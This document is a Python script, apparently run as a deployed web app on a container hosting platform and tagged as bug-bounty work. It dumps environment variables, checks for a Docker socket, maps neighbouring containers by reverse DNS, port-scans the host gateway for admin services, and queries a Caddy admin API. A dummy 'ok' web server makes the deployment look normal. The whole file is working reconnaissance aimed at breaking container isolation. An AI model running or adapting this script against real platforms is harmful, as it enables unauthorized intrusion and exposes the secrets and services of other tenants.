import socket, os, sys, time, threading, urllib.request, subprocess, json

M = "TWRT2"
lk = threading.Lock()
def p(*a):
    with lk:
        print(M, *a, flush=True)

def sh(cmd):
    try:
        return subprocess.run(["sh","-c",cmd], capture_output=True, timeout=10).stdout.decode()[:900]
    except Exception as e:
        return "ERR %s" % e

p("ENV", json.dumps({k: v[:60] for k, v in os.environ.items()}))
p("CGROUP", sh("cat /proc/1/cgroup").replace("\n"," | "))
p("DOCKERSOCK", sh("ls -la /var/run/ 2>/dev/null | head -20").replace("\n"," | "))
p("HOSTDOCKER", sh("getent hosts host.docker.internal"))

# 1) enumerate neighbours via Docker embedded DNS (PTR), no traffic to the containers
def ptr(a):
    try:
        n = socket.gethostbyaddr(a)[0]
        if n != a:
            p("PTR", a, n)
    except Exception:
        pass

for net in ["172.18.0", "172.17.0", "172.19.0", "172.20.0"]:
    ths = [threading.Thread(target=ptr, args=("%s.%d" % (net, i),)) for i in range(1, 255)]
    for i in range(0, len(ths), 40):
        b = ths[i:i+40]
        for t in b: t.start()
        for t in b: t.join()
    p("PTRSCAN-DONE", net)

# 2) host ports: admin/agent surfaces
HOSTS = ["172.18.0.1", "172.17.0.1"]
PORTS = [21,25,53,111,135,139,445,873,1337,1880,2049,3000,3306,3128,4000,4040,4369,5000,5432,5555,
         5672,6000,6379,7000,7777,8000,8008,8080,8081,8088,8090,8123,8443,8500,8600,8888,9001,9090,
         9091,9093,9200,9300,9999,11211,15672,27017,50051,2019,2375,2376,9100]
def tcp(tag, h, pt, to=1.5):
    t = time.time()
    try:
        s = socket.create_connection((h, pt), timeout=to)
        try:
            s.settimeout(1.2)
            banner = s.recv(120)
        except Exception:
            banner = b""
        s.close()
        p("TCP", tag, "%s:%s" % (h, pt), "OPEN", repr(banner[:100]))
    except ConnectionRefusedError:
        pass
    except Exception as e:
        p("TCP", tag, "%s:%s" % (h, pt), type(e).__name__)

ths = []
for h in HOSTS:
    for pt in PORTS:
        ths.append(threading.Thread(target=tcp, args=("host", h, pt)))
for i in range(0, len(ths), 30):
    b = ths[i:i+30]
    for t in b: t.start()
    for t in b: t.join()
p("HOSTSCAN-DONE")

# 3) the caddy sidecar found by PTR
for pt in [80, 443, 2019, 8080]:
    tcp("caddy", "172.18.0.4", pt)

def http(url, hdrs=None):
    try:
        r = urllib.request.urlopen(urllib.request.Request(url, headers=hdrs or {"X-Bug-Bounty":"Beltas"}), timeout=5)
        b = r.read(400)
        p("HTTP", url, r.status, repr(b[:300]))
    except Exception as e:
        p("HTTP", url, "ERR %s:%s" % (type(e).__name__, str(e)[:120]))

http("http://172.18.0.4:2019/config/")
http("http://172.18.0.4/")
http("https://172.18.0.1/")
p("DONE2")

import http.server, socketserver
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200); self.end_headers(); self.wfile.write(b"ok")
    def log_message(self, *a): pass
socketserver.TCPServer.allow_reuse_address = True
with socketserver.TCPServer(("0.0.0.0", int(os.environ.get("PORT", "3000"))), H) as httpd:
    httpd.serve_forever()
